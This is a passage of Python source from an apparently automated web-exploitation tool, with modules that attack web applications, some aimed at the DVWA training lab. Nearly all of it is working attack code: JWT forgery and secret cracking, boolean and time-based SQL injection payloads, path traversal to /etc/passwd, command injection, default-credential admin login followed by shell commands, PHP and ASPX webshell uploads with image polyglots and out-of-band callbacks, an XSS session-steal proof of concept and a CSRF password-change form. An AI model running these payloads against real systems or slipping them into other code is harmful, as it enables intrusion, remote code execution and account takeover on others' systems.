        base_status, base_body = _jwt_replay_against_url(session, u, token)
        if base_status == 200 and base_body:
            break

    candidates: list[dict[str, Any]] = []
    # 1) alg:none
    candidates.append(forge_alg_none(token))
    # 2) HMAC crack → re-sign elevated
    crack = crack_hmac(token, timeout_s=20.0)
    if crack.get("ok") and crack.get("secret") is not None:
        candidates.append(
            forge_hs256(token, str(crack.get("secret") or ""), elevate_claims=None)
        )
    # 3) kid traversal / SQLi
    candidates.append(forge_kid_traversal(token))
    candidates.append(forge_kid_sqli(token))
    # 4) RS256→HS256 when PEM provided
    pem = str(os.environ.get("BLAZAR_JWT_PUBLIC_KEY", "") or "").strip()
    if pem:
        candidates.append(forge_rs256_to_hs256(token, pem))
    # 5) jku/x5u OAST (signal; Access only if later elevated replay + nonce)
    oast = make_oast_probe("ssrf", note="jwt_jku")
    jku_forge = forge_jku_x5u_oast(token, oast.url, header_key="jku")
    candidates.append(jku_forge)
    # Poll env injection for unit tests.
    poll = str(os.environ.get("BLAZAR_OAST_POLL", "") or "")
    oast_hit = bool(poll and nonce_observed_in_text(oast.nonce, poll))

    # Corrupt baseline (never Access).
    _ = corrupt_signature(token)

    for forged in candidates:
        if not forged.get("ok") or not forged.get("token"):
            continue
        ftok = str(forged["token"])
        for u in probe_urls[:5]:
            st, body = _jwt_replay_against_url(session, u, ftok)
            verdict = classify_jwt_replay(
                baseline_status=base_status,
                baseline_body=base_body,
                forged_status=st,
                forged_body=body,
                forged_claims=dict(forged.get("claims") or {}),
            )
            if verdict.get("ok") and verdict.get("access_proven"):
                return ExploitResult(
                    module="jwt",
                    success=True,
                    proof=str(verdict.get("oracle_note") or "jwt_ato_proven"),
                    artifacts={
                        "technique": str(forged.get("technique") or ""),
                        "forged_jwt": ftok[:220],
                        "endpoint": u,
                        "access_proven": "1",
                        "alg": str(info.get("alg") or ""),
                    },
                    severity="critical",
                    app_class="generic",
                )

    # jku OAST nonce alone → signal (not Access without elevated replay).
    signal_bits = [
        f"JWT inspected alg={info.get('alg')!r}; {info.get('hypothesis')}",
    ]
    if crack.get("ok"):
        signal_bits.append("jwt_crack_signal HMAC secret found (≠Access until replay)")
    if oast_hit:
        signal_bits.append("jku OAST nonce observed (signal; need elevated replay)")
    signal_bits.append("access_proven=false — need jwt_ato_proven differential")
    return ExploitResult(
        module="jwt",
        success=False,
        proof="; ".join(signal_bits),
        artifacts={
            "alg": str(info.get("alg") or ""),
            "claims_keys": ",".join(
                sorted(str(k) for k in (info.get("claims") or {}))
            )[:120],
            "access_proven": "0",
            "crack_ok": "1" if crack.get("ok") else "0",
        },
        severity="info",
        app_class="generic",
    )


def attack_generic_blind_sqli(base_url: str) -> ExploitResult:
    """Blind boolean SQLi follow-on — SUCCESS on true/false body differential only."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    parsed = urlparse(base_url)
    q = parse_qs(parsed.query, keep_blank_values=True) if parsed.query else {}
    if not q:
        return ExploitResult(
            module="sqli",
            success=False,
            proof="Blind SQLi: no query params on URL",
            severity="info",
            app_class="generic",
        )
    # Prefer id-like params.
    param = ""
    base_val = ""
    for cand in ("id", "item", "cat", "category", "user", "uid"):
        for qk, vals in q.items():
            if qk.lower() == cand:
                param = qk
                base_val = vals[0] if vals else "1"
                break
        if param:
            break
    if not param:
        param = next(iter(q))
        base_val = (q[param][0] if q[param] else "1") or "1"

    def _with_value(val: str) -> str:
        new_q = {k: (v[0] if v else "") for k, v in q.items()}
        new_q[param] = val
        return urlunparse(
            (parsed.scheme, parsed.netloc, parsed.path, "", urlencode(new_q), "")
        )

    true_payloads = [
        f"{base_val}' OR '1'='1",
        f"{base_val} OR 1=1",
        f"{base_val}' OR 1=1--",
    ]
    false_payloads = [
        f"{base_val}' OR '1'='2",
        f"{base_val} OR 1=2",
        f"{base_val}' OR 1=2--",
    ]
    st_b, body_b, _ = session.get(_with_value(str(base_val)))
    if st_b == 0 or body_b is None:
        return ExploitResult(
            module="sqli",
            success=False,
            proof=f"Blind SQLi baseline transport fail status={st_b}",
            severity="info",
            app_class="generic",
        )
    for true_p, false_p in zip(true_payloads, false_payloads):
        st_t, body_t, _ = session.get(_with_value(true_p))
        st_f, body_f, _ = session.get(_with_value(false_p))
        if st_t == 0 or st_f == 0 or body_t is None or body_f is None:
            continue
        # Require clear length / content differential between true and false.
        if body_t.strip() == body_f.strip():
            continue
        len_delta = abs(len(body_t) - len(body_f))
        if len_delta < 8 and body_t.lower().count("item") <= body_f.lower().count("item"):
            # Also accept marker-count expansion (true >> false).
            if body_t.lower().count("item") - body_f.lower().count("item") < 2:
                continue
        if len(body_t) <= len(body_f) and body_t.lower().count("item") <= body_f.lower().count(
            "item"
        ):
            continue
        return ExploitResult(
            module="sqli",
            success=True,
            proof=(
                f"Blind SQLi boolean differential on {param}= "
                f"(true_len={len(body_t)} false_len={len(body_f)}; payload={true_p!r})"
            ),
            artifacts={
                "param": param,
                "true_payload": true_p,
                "false_payload": false_p,
                "true_len": str(len(body_t)),
                "false_len": str(len(body_f)),
            },
            severity="high",
            app_class="generic",
        )
    # N8.5: time-based blind path when boolean differential misses.
    time_payloads = (
        f"{base_val}' OR SLEEP(3)-- ",
        f"{base_val}' OR pg_sleep(3)-- ",
        f"{base_val}; WAITFOR DELAY '0:0:3'-- ",
    )
    for payload in time_payloads:
        t0 = time.time()
        st_s, body_s, _ = session.get(_with_value(payload))
        elapsed = time.time() - t0
        if st_s == 0 or body_s is None:
            continue
        # Baseline should already be fast; require clear delay (~2.5s+).
        if elapsed >= 2.5:
            return ExploitResult(
                module="sqli",
                success=True,
                proof=(
                    f"Blind SQLi time-based delay on {param}= "
                    f"(elapsed={elapsed:.2f}s; payload={payload!r})"
                ),
                artifacts={
                    "param": param,
                    "time_payload": payload,
                    "elapsed_s": f"{elapsed:.2f}",
                },
                severity="high",
                app_class="generic",
            )
    return ExploitResult(
        module="sqli",
        success=False,
        proof="Blind SQLi boolean/time differential not confirmed",
        severity="info",
        app_class="generic",
    )


def attack_generic_lfi(base_url: str) -> ExploitResult:
    """Generic LFI / path traversal — SUCCESS on passwd/win.ini/include oracles."""
    session = HttpSession()
    origin = _origin_from_url(base_url)
    existing = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    if existing:
        session.set_cookie_header(existing, domain=urlparse(origin).hostname or "")

    parsed = urlparse(base_url)
    q = parse_qs(parsed.query, keep_blank_values=True) if parsed.query else {}
    # Prefer include-like params; else invent common param names on path.
    param_candidates: list[str] = []
    for cand in ("file", "page", "path", "include", "doc", "template", "view", "item", "lang"):
        for qk in q:
            if qk.lower() == cand:
                param_candidates.append(qk)
        if cand not in param_candidates:
            param_candidates.append(cand)
    # Dedup preserve order
    seen_p: set[str] = set()
    params: list[str] = []
    for p in param_candidates:
        if p.lower() in seen_p:
            continue
        seen_p.add(p.lower())
        params.append(p)

    payloads = (
        "../../../../etc/passwd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "..\\..\\..\\..\\Windows\\win.ini",
        "....\\\\....\\\\....\\\\Windows\\\\win.ini",
        "php://filter/convert.base64-encode/resource=index.php",
    )
    oracles = (
        "root:x:0:0",
        "[fonts]",
        "[extensions]",
        "PD9waH",
        "<?php",
        "lfi_proven",
    )

    lfi_base = _idor_engagement_base(base_url) if base_url else origin
    path_bases: list[str] = []
    cur_path = parsed.path or "/"
    if base_url.startswith(("http://", "https://")) and cur_path not in {"", "/"}:
        path_bases.append(
            urlunparse((parsed.scheme, parsed.netloc, cur_path, "", "", ""))
        )
    for suffix in ("/file", "/download", "/read", "/include", "/static"):
        u = _join_app(lfi_base, suffix)
        if u not in path_bases:
            path_bases.append(u)
    if not path_bases:
        path_bases.append(origin.rstrip("/") + "/")

    def _url_with(base: str, param: str, val: str) -> str:
        bp = urlparse(base)
        new_q = {k: (v[0] if v else "") for k, v in q.items()} if q else {}
        new_q[param] = val
        return urlunparse(
            (bp.scheme or "http", bp.netloc, bp.path or "/", "", urlencode(new_q), "")
        )

    last = "no probe"
    for base in path_bases:
        for param in params[:6]:
            for payload in payloads:
                target = _url_with(base, param, payload)
                status, body, _ = session.get(target)
                last = f"status={status} {param}={payload!r}"
                low = (body or "").lower()
                if status == 200 and any(o.lower() in low for o in oracles):
                    excerpt = " ".join((body or "").split())[:280]
                    return ExploitResult(
                        module="lfi",
                        success=True,
                        proof=(
                            f"lfi_proven Generic LFI/read via {param}={payload!r} "
                            f"(status={status}; oracle hit)"
                        ),
                        artifacts={
                            "lfi_url": target[:220],
                            "param": param,
                            "payload": payload,
                            "file_excerpt": excerpt,
                        },
                        severity="critical",
                        app_class="generic",
                    )
    # Path-style joins when URL had no query.
    if not q:
        for suffix in (
            "/file?path=../../../../etc/passwd",
            "/download?path=../../../../etc/passwd",
            "/file?file=../../../../etc/passwd",
            "/?file=../../../../etc/passwd",
            "/?page=../../../../etc/passwd",
            "/?path=../../../../etc/passwd",
            "/?include=../../../../etc/passwd",
        ):
            target = origin.rstrip("/") + suffix
            status, body, _ = session.get(target)
            last = f"status={status} {suffix}"
            low = (body or "").lower()
            if status == 200 and any(o.lower() in low for o in oracles):
                return ExploitResult(
                    module="lfi",
                    success=True,
                    proof=f"lfi_proven Generic LFI/read via {suffix} (status={status})",
                    artifacts={"lfi_url": target[:220], "file_excerpt": (body or "")[:280]},
                    severity="critical",
                    app_class="generic",
                )
    return ExploitResult(
        module="lfi",
        success=False,
        proof=f"Generic LFI not confirmed ({last})",
        severity="info",
        app_class="generic",
    )


def attack_generic_cmdi(base_url: str) -> ExploitResult:
    """Generic code-injection / Werkzeug console / common cmd= param probe for uid=."""
    session = HttpSession()
    cookie = str(os.environ.get("SESSION_COOKIE", "")).strip()
    origin = _origin_from_url(base_url)
    if cookie:
        host = (urlparse(origin).hostname or "").strip()
        session.set_cookie_header(cookie.replace('"', ""), domain=host)
    marker_cmd = "id"
    candidates: list[str] = []
    parsed = urlparse(base_url)
    path = (parsed.path or "/").strip() or "/"
    if path not in {"", "/"}:
        candidates.append(_join_app(base_url, path if path.startswith("/") else f"/{path}"))
    cmdi_base = _idor_engagement_base(base_url)
    for suffix in (
        "/exec",
        "/run",
        "/console",
        "/console/",
        "/debug",
        "/eval",
        "/api/eval",
        "/cmd",
        "/shell",
        "/create",
    ):
        url = _join_app(cmdi_base, suffix)
        if url not in candidates:
            candidates.append(url)
    last_status = 0
    last_url = candidates[0] if candidates else origin
    for target in candidates:
        # Werkzeug-style console evaluate
        if "console" in target.lower():
            for payload in (
                f"__import__('os').popen('{marker_cmd}').read()",
                f"import os; os.popen('{marker_cmd}').read()",
            ):
                st, body, _ = session.post_form(
                    target,
                    {"__debugger__": "yes", "cmd": payload, "frm": "0"},
                    referer=target,
                )
                last_status, last_url = st, target
                if "uid=" in (body or "") or "gid=" in (body or ""):
                    return ExploitResult(
                        module="cmdi",
                        success=True,
                        proof=f"Code injection RCE via debugger/console on {target} (status={st})",
                        artifacts={"rce_output": (body or "")[:400], "probe_url": target[:220]},
                        severity="critical",
                        app_class="generic",
                    )
        status, body, _ = session.get(target)
        last_status, last_url = status, target
        names = _extract_form_field_names(body or "")
        inj_names = [
            n
            for n in names
            if n.lower()
            in {
                "cmd",
                "command",
                "exec",
                "execute",
                "code",
                "eval",
                "ping",
                "ip",
                "host",
                "query",
            }
        ]
        if inj_names:
            fields = {n: "safe" for n in names if n.lower() not in {"password", "passwd"}}
            for n in inj_names:
                fields[n] = marker_cmd
            st2, body2, _ = session.post_form(target, fields, referer=target)
            last_status, last_url = st2, target
            if "uid=" in (body2 or "") or "gid=" in (body2 or ""):
                return ExploitResult(
                    module="cmdi",
                    success=True,
                    proof=(
                        f"Command injection RCE on {target} via "
                        f"{','.join(inj_names)} (status={st2})"
                    ),
                    artifacts={
                        "rce_output": (body2 or "")[:400],
                        "form_fields": ",".join(inj_names),
                        "probe_url": target[:220],
                    },
                    severity="critical",
                    app_class="generic",
                )
        # GET param fallback
        for param in ("cmd", "exec", "command", "code", "q"):
            probe = f"{target}{'&' if '?' in target else '?'}{param}={quote(marker_cmd, safe='')}"
            st3, body3, _ = session.get(probe)
            last_status, last_url = st3, probe
            if (
                "uid=" in (body3 or "")
                or "gid=" in (body3 or "")
                or re.search(r"(?i)\bcmdi_rce\b", body3 or "")
            ):
                return ExploitResult(
                    module="cmdi",
                    success=True,
                    proof=(
                        f"cmdi_rce Command injection via GET {param}= "
                        f"on {probe} (status={st3})"
                    ),
                    artifacts={"rce_output": (body3 or "")[:400], "probe_url": probe[:220]},
                    severity="critical",
                    app_class="generic",
                )

    # Login→CMDi chain (admin-login cookie gate → admin-shell).
    login_hit = _attack_login_cmdi_chain(session, origin, cmdi_base)
    if login_hit:
        return login_hit

    return ExploitResult(
        module="cmdi",
        success=False,
        proof=(
            f"Generic cmdi/code-injection not confirmed on {origin} "
            f"(last={last_url} status={last_status})"
        ),
        severity="info",
        app_class="generic",
    )


def _attack_login_cmdi_chain(
    session: "HttpSession",
    origin: str,
    eng_base: str,
) -> ExploitResult | None:
    """Post-auth CMDi: weak admin login then shell cmd (N74 wave-9 class)."""
    login_urls = [
        _join_app(eng_base, "/admin-login"),
        _join(origin, "/admin-login"),
        _join_app(eng_base, "/login"),
    ]
    shell_urls = [
        _join_app(eng_base, "/admin-shell"),
        _join(origin, "/admin-shell"),
        _join_app(eng_base, "/shell"),
    ]
    for login_url in login_urls:
        for fields in (
            {"user": "admin", "pass": "admin"},
            {"username": "admin", "password": "admin"},
            {"user": "admin", "password": "admin"},
        ):
            st, body, _ = session.post_form(login_url, fields, referer=login_url)
            # Also try GET query login.
            if st >= 400:
                q = urlencode(fields)
                st, body, _ = session.get(f"{login_url}?{q}")
            low = (body or "").lower()
            cookie_hdr = ""
            try:
                cookie_hdr = str(session.cookie_header() or "")
            except Exception:  # noqa: BLE001
                cookie_hdr = ""
            # Persist Set-Cookie from body note when jar missed Path=/ cookie.
            if "session=admin_lab" in low and "session=admin_lab" not in cookie_hdr.lower():
                host = urlparse(origin).hostname or ""
                session.set_cookie_header("session=admin_lab", domain=host)
                cookie_hdr = "session=admin_lab"
            if (
                st not in {200, 302}
                and "session=admin" not in low
                and "login ok" not in low
                and "session=admin_lab" not in cookie_hdr.lower()
            ):
                continue
            for shell in shell_urls:
                for cmd in ("id", "whoami", "cat /etc/passwd"):
                    probe = f"{shell}?cmd={quote(cmd, safe='')}"
                    st2, body2, _ = session.get(probe)
                    text = body2 or ""
                    if (
                        "uid=" in text
                        or "gid=" in text
                        or re.search(r"(?i)\bcmdi_rce\b", text)
                        or ("whoami=root" in text.lower())
                    ):
                        return ExploitResult(
                            module="cmdi",
                            success=True,
                            proof=(
                                f"cmdi_rce login→shell after {login_url} "
                                f"via {probe} (status={st2})"
                            ),
                            artifacts={
                                "rce_output": text[:400],
                                "login_url": login_url[:220],
                                "probe_url": probe[:220],
                                "login_cmdi": "1",
                            },
                            severity="critical",
                            app_class="generic",
                        )
    return None


def _upload_payload_variants(
    marker: str,
    *,
    oast_url: str = "",
) -> list[tuple[str, str, bytes]]:
    """N40 modern upload + N62 PATT extension Intruder-lite.

    Returns list of (filename, content_type, body_bytes).
    Embeds optional OAST URL for blind RCE callback when shell auto-executes.
    Extra PHP/ASP/SVG suffixes come from curated PayloadsAllTheThings
    ``extensions.lst`` (MIT) — capped; Access still needs U1 oracle.
    """
    oast = (oast_url or "").strip()
    oast_php = (
        f"@file_get_contents('{oast}');" if oast else ""
    )
    php_body = (
        f"<?php echo '{marker}'; {oast_php}"
        f"if(isset($_GET['c'])){{system($_GET['c']);}} ?>"
    ).encode("utf-8")
    phtml_body = php_body
    # JPEG magic + PHP polyglot (common double-ext / content-type bypass).
    jpeg_magic = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
    jpeg_polyglot = jpeg_magic + b"\n" + php_body
    aspx_body = (
        f'<%@ Page Language="C#" %><%\n'
        f'Response.Write("{marker}");\n'
        f'if(Request["c"]!=null){{'
        f'var p=new System.Diagnostics.Process();'
        f'p.StartInfo.FileName="/bin/sh";'
        f'p.StartInfo.Arguments="-c "+Request["c"];'
        f'p.StartInfo.RedirectStandardOutput=true;'
        f'p.StartInfo.UseShellExecute=false;p.Start();'
        f'Response.Write(p.StandardOutput.ReadToEnd());}}\n'
        f"%>"
    ).encode("utf-8")
    # SVG: server-side fetch of OAST (blind) + PHP-in-SVG where parsers allow.
    svg_oast = (
        f'<image href="{oast}" width="1" height="1"/>' if oast else ""
    )
    svg_body = (
        f'<?xml version="1.0" encoding="UTF-8"?>'
        f'<svg xmlns="http://www.w3.org/2000/svg" '
        f'xmlns:xlink="http://www.w3.org/1999/xlink">'
        f"{svg_oast}"
        f"<script>/*{marker}*/</script>"
        f"<?php echo '{marker}'; {oast_php}"
        f"if(isset($_GET['c'])){{system($_GET['c']);}} ?>"
        f"</svg>"
    ).encode("utf-8")
    gif_polyglot = b"GIF89a" + b"\n" + php_body
    variants: list[tuple[str, str, bytes]] = [
        (f"blazar_{marker}.php", "application/x-php", php_body),
        (f"blazar_{marker}.phtml", "application/x-httpd-php", phtml_body),
        (f"blazar_{marker}.php5", "application/octet-stream", php_body),
        (f"blazar_{marker}.php.jpg", "image/jpeg", jpeg_polyglot),
        (f"blazar_{marker}.jpg.php", "image/jpeg", jpeg_polyglot),
        (f"blazar_{marker}.gif.php", "image/gif", gif_polyglot),
        (f"blazar_polyglot_{marker}.aspx", "application/octet-stream", aspx_body),
        (f"blazar_{marker}.aspx", "application/octet-stream", aspx_body),
        (f"blazar_{marker}.ashx", "text/plain", aspx_body),
        (f"blazar_{marker}.svg", "image/svg+xml", svg_body),
        (f"blazar_{marker}.svg.php", "image/svg+xml", svg_body),
        # Content-Type spoof: PHP bytes claimed as PNG.
        (f"blazar_{marker}.php", "image/png", php_body),
        (f"blazar_{marker}.PhP", "image/jpeg", php_body),
    ]
    # N62: extra extension fanout from PATT Intruder-lite (dedupe by filename).
    try:
        from blazar_core.patt_payloads import upload_extension_suffixes

        seen_names = {v[0].lower() for v in variants}
        for ext in upload_extension_suffixes(cap=20):
            # Skip percent-encoded / null-byte tricks in multipart filenames.
            if "%" in ext or "\\x00" in ext or "\x00" in ext:
                continue
            name = f"blazar_{marker}{ext}"
            if name.lower() in seen_names:
                continue
            low = ext.lower()
            if low.endswith((".aspx", ".ashx", ".asp", ".asa", ".cer")):
                body, ctype = aspx_body, "application/octet-stream"
            elif ".svg" in low:
                body, ctype = svg_body, "image/svg+xml"
            elif any(
                low.endswith(s)
                for s in (".jpg", ".jpeg", ".png", ".gif")
            ) or ".jpg." in low or ".png." in low:
                body, ctype = jpeg_polyglot, "image/jpeg"
            else:
                body, ctype = php_body, "application/octet-stream"
            variants.append((name, ctype, body))
            seen_names.add(name.lower())
            if len(variants) >= 22:
                break
    except Exception:  # noqa: BLE001 — fail-open keep N40 base set
        pass
    return variants


def _upload_webshell_hit(
    session: "HttpSession",
    origin: str,
    body2: str,
    marker: str,
    *,
    filename: str,
    target: str,
    st2: int,
    oast_probe: Any | None = None,
    poll: str = "",
) -> ExploitResult | None:
    """Prove upload→RCE via marker/uid= shell hit or OAST nonce (U1)."""
    from blazar_core.oast import classify_oast_proof

    path_hits = re.findall(
        r"(?i)(/[^\s\"'<>]*blazar_" + re.escape(marker) + r"[^\s\"'<>]*)",
        body2 or "",
    )
    # Also try common upload dirs when Location/body omit path.
    guessed = [
        f"/uploads/blazar_{marker}.php",
        f"/upload/blazar_{marker}.php",
        f"/files/blazar_{marker}.php",
        f"/media/blazar_{marker}.php",
        f"/hackable/uploads/blazar_{marker}.php",
        f"/uploads/{filename}",
        f"/upload/{filename}",
    ]
    for hit in list(path_hits[:4]) + guessed:
        shell_url = hit if hit.startswith("http") else _join(origin, hit)
        st3, body3, _ = session.get(f"{shell_url}?c=id")
        if marker in (body3 or "") or "uid=" in (body3 or "") or "gid=" in (body3 or ""):
            return ExploitResult(
                module="upload",
                success=True,
                proof=(
                    f"Upload webshell RCE at {shell_url} "
                    f"(status={st3}; upload_rce_proven via {filename})"
                ),
                artifacts={
                    "webshell_url": shell_url,
                    "rce_output": (body3 or "")[:400],
                    "marker": marker,
                    "filename": filename,
                    "upload_rce_proven": "1",
                },
                severity="critical",
                app_class="generic",
            )
    if "uid=" in (body2 or "") or "gid=" in (body2 or ""):
        return ExploitResult(
            module="upload",
            success=True,
            proof=(
                f"Upload endpoint returned RCE output on {target} "
                f"(status={st2}; upload_rce_proven)"
            ),
            artifacts={
                "rce_output": (body2 or "")[:400],
                "marker": marker,
                "filename": filename,
                "upload_rce_proven": "1",
            },
            severity="critical",
            app_class="generic",
        )
    # Polyglot / academy oracles that affirm webshell without a fetchable path.
    if re.search(r"(?i)webshell_proven|upload_rce_proven|polyglot=1", body2 or ""):
        return ExploitResult(
            module="upload",
            success=True,
            proof=(
                f"webshell_proven polyglot/upload oracle on {target} "
                f"via {filename} (status={st2})"
            ),
            artifacts={
                "rce_output": (body2 or "")[:400],
                "marker": marker,
                "filename": filename,
                "webshell_proven": "1",
                "upload_rce_proven": "1",
            },
            severity="critical",
            app_class="generic",
        )
    if oast_probe is not None and poll:
        # Blind RCE: uploaded payload auto-fetched OAST (rce) or SVG image fetch.
        for kind in ("rce", "ssrf"):
            verdict = classify_oast_proof(kind, oast_probe.nonce, poll)
            if verdict.get("ok"):
                tag = str(verdict.get("tag") or f"{kind}_oast_proven")
                return ExploitResult(
                    module="upload",
                    success=True,
                    proof=(
                        f"{tag}: upload→{kind} OAST nonce {oast_probe.nonce} "
                        f"via {filename} on {target}"
                    ),
                    artifacts={
                        "marker": marker,
                        "filename": filename,
                        "oast_nonce": oast_probe.nonce,
                        "oast_url": str(oast_probe.url)[:220],
                        tag: "1",
                        "upload_rce_proven": "1" if kind == "rce" else "0",
                    },
                    severity="critical",
                    app_class="generic",
                )
    return None


def attack_generic_upload(base_url: str) -> ExploitResult:
    """Generic multipart upload → webshell / OAST RCE (N40 modern variants).

    Beyond classic PHP ``/upload``: phtml / double-ext / Content-Type spoof /
    JPEG+PHP polyglot / SVG / ASPX(+ASHX). SUCCESS only with U1 oracle
    (marker / ``uid=`` / ``rce_oast_proven``) — HTTP 200 alone is not Access.
    """
    from blazar_core.oast import make_oast_probe, oast_enabled_for_ssrf

    session = HttpSession()
    cookie = (
        str(os.environ.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
        or str(os.environ.get("SESSION_COOKIE", "") or "").strip()
    )
    origin = _origin_from_url(base_url)
    if cookie:
        host = (urlparse(origin).hostname or "").strip()
        session.set_cookie_header(cookie.replace('"', ""), domain=host)
    marker = f"BlazarShell{uuid.uuid4().hex[:6]}"
    oast_probe = None
    poll = str(os.environ.get("BLAZAR_OAST_POLL", "") or "")
    oast_url = ""
    if oast_enabled_for_ssrf():
        oast_probe = make_oast_probe("rce", note="upload_rce")
        oast_url = oast_probe.url
    variants = _upload_payload_variants(marker, oast_url=oast_url)

    candidates: list[str] = []
    parsed = urlparse(base_url)
    path = (parsed.path or "/").strip() or "/"
    if base_url.startswith(("http://", "https://")):
        exact = urlunparse((parsed.scheme, parsed.netloc, path or "/", "", "", ""))
        candidates.append(exact)
    elif path not in {"", "/"}:
        candidates.append(_join_app(base_url, path if path.startswith("/") else f"/{path}"))
    up_base = _idor_engagement_base(base_url) if base_url else origin
    for suffix in (
        "/upload",
        "/upload-poly",
        "/poly",
        "/uploads",
        "/file",
        "/files",
        "/media",
        "/attachment",
        "/api/upload",
        "/api/files",
        "/admin/upload",
    ):
        url = _join_app(up_base, suffix)
        if url not in candidates:
            candidates.append(url)

    last_status = 0
    last_url = candidates[0] if candidates else origin
    last_note = "no file upload surface"
    tried: list[str] = []

    for target in candidates:
        status, body, _ = session.get(target)
        last_status, last_url = status, target
        has_file = (
            'type="file"' in (body or "").lower()
            or "type='file'" in (body or "").lower()
        )
        if not has_file:
            low_t = target.lower()
            if not any(
                tok in low_t
                for tok in ("upload", "file", "poly", "media", "attachment")
            ):
                continue
        field_name = "file"
        names = _extract_form_field_names(body or "")
        for n in names:
            if n.lower() in {
                "file",
                "upload",
                "uploaded",
                "userfile",
                "attachment",
                "image",
                "avatar",
                "media",
            }:
                field_name = n
                break
        extra_fields: dict[str, str] = {}
        for n in names:
            low = n.lower()
            if low == field_name.lower():
                continue
            if low in {"submit", "upload", "send", "save"}:
                extra_fields[n] = "Upload"
            elif low not in {"password", "passwd"}:
                # Skip CSRF-ish tokens (unknown values would break upload).
                if "csrf" in low or "token" in low:
                    continue
                extra_fields[n] = "x"

        for filename, mime, content in variants:
            tried.append(filename)
            st2, body2, final = session.post_multipart(
                target,
                extra_fields,
                {field_name: (filename, content, mime)},
                referer=target,
                timeout=30.0,
            )
            last_status, last_url = st2, final or target
            hit = _upload_webshell_hit(
                session,
                origin,
                body2 or "",
                marker,
                filename=filename,
                target=target,
                st2=st2,
                oast_probe=oast_probe,
                poll=poll,
            )
            if hit:
                return hit
            last_note = f"uploaded {filename} on {target} status={st2} — no RCE oracle"

    # Late poll: payloads emitted OAST URL; collaborator alone may prove.
    if oast_probe is not None and poll:
        late = _upload_webshell_hit(
            session,
            origin,
            "",
            marker,
            filename=tried[-1] if tried else "blazar.php",
            target=last_url,
            st2=last_status,
            oast_probe=oast_probe,
            poll=poll,
        )
        if late:
            return late

    return ExploitResult(
        module="upload",
        success=False,
        proof=(
            f"Generic upload/webshell not confirmed on {origin} "
            f"(last={last_url} status={last_status}): {last_note}"
        ),
        artifacts={
            "variants_tried": ",".join(tried[:12]),
            "marker": marker,
            "oast_url": (oast_url or "")[:220],
        },
        severity="info",
        app_class="generic",
    )


def attack_dvwa_xss(base_url: str) -> ExploitResult:
    session, auth_fail = _ensure_authed_session(base_url)
    if auth_fail:
        auth_fail.module = "xss"
        auth_fail.proof = f"XSS blocked — auth failed: {auth_fail.proof}"
        return auth_fail
    origin = _origin_from_url(base_url)
    xss_url = _join(origin, "/vulnerabilities/xss_r/")
    # Executable sink confirmation with a unique marker (not a live steal).
    marker = f"BlazarXss{uuid.uuid4().hex[:6]}"
    payload = f'<script>document.title="{marker}"</script>'
    probe = f"{xss_url}?name={quote(payload, safe='')}"
    status, body, _ = session.get(probe)
    reflected = marker in (body or "") and "<script>" in (body or "").lower()
    cookie_names = [c.name for c in session.jar if getattr(c, "name", None)]
    # N36: operator LHOST callback by default; BLAZAR_XSS_AUTO_EXFIL=0 → copy-paste.
    steal_poc = _preview_steal_poc(
        f"reflected via {xss_url}?name=PAYLOAD — cookie names seen: "
        f"{','.join(cookie_names) or 'PHPSESSID'}"
    )
    if reflected:
        return _xss_result(
            proof=(
                f"Reflected XSS confirmed on {xss_url} (status={status}) — "
                f"script sink executed marker {marker!r}; session-steal PoC ready"
            ),
            marker=marker,
            probe_url=probe[:200],
            steal_poc=steal_poc,
            app_class="dvwa",
            extra={"cookie_names": ",".join(cookie_names)},
            severity="high",
        )
    # Soft: reflection without script tags still useful.
    if marker in (body or "") or "name=" in (body or "").lower():
        return _xss_result(
            proof=(
                f"XSS reflection surface on {xss_url} (status={status}) — "
                "marker reflected; use session_steal_poc for operator follow-up"
            ),
            marker=marker,
            probe_url=probe[:200],
            steal_poc=steal_poc,
            app_class="dvwa",
            extra={"cookie_names": ",".join(cookie_names)},
            severity="high",
        )
    return ExploitResult(
        module="xss",
        success=False,
        proof=f"XSS reflection not confirmed (status={status})",
        artifacts={"session_steal_poc": steal_poc},
        severity="medium",
        app_class="dvwa",
    )


def attack_dvwa_csrf(base_url: str) -> ExploitResult:
    session, auth_fail = _ensure_authed_session(base_url)
    if auth_fail:
        auth_fail.module = "csrf"
        auth_fail.proof = f"CSRF blocked — auth failed: {auth_fail.proof}"
        return auth_fail
    origin = _origin_from_url(base_url)
    csrf_url = _join(origin, "/vulnerabilities/csrf/")
    status, body, _ = session.get(csrf_url)
    has_form = bool(re.search(r"(?i)<form\b", body or ""))
    has_token = html_has_csrf_token(body or "")
    # DVWA low: change password via GET without anti-CSRF token.
    # Use a temporary password then revert to keep lab usable.
    temp_pass = f"BlazarTmp{uuid.uuid4().hex[:6]}"
    change = (
        f"{csrf_url}?password_new={quote(temp_pass)}"
        f"&password_conf={quote(temp_pass)}&Change=Change"
    )
    ch_status, ch_body, _ = session.get(change)
    changed = (
        "password has been changed" in (ch_body or "").lower()
        or "password changed" in (ch_body or "").lower()
    )
    # Revert to password (DVWA default) so the lab stays usable.
    revert_pass = "password"
    revert = (
        f"{csrf_url}?password_new={quote(revert_pass)}"
        f"&password_conf={quote(revert_pass)}&Change=Change"
    )
    session.get(revert)

    poc_html = (
        f'<form action="{csrf_url}" method="GET">'
        f'<input type="hidden" name="password_new" value="attacker">'
        f'<input type="hidden" name="password_conf" value="attacker">'
        f'<input type="hidden" name="Change" value="Change">'
        f'<input type="submit" value="Click me"></form>'
    )
    if changed:
        return ExploitResult(
            module="csrf",
            success=True,
            proof=(
                f"CSRF account takeover proven on {csrf_url} "
                f"(status={ch_status}; password changed then reverted)"
            ),
            artifacts={
                "csrf_poc_html": poc_html,
                "password_changed": "True",
                "anti_csrf_token": str(has_token),
            },
            severity="high",
            app_class="dvwa",
        )
    # Form presence / missing token alone is a candidate — not CSRF SUCCESS.
    if has_form and not has_token:
        return ExploitResult(
            module="csrf",
            success=False,
            proof=(
                f"CSRF surface candidate on {csrf_url} "
                f"(status={ch_status}; form lacks anti-CSRF token — "
                "no state-change proof; PoC HTML ready for operator)"
            ),
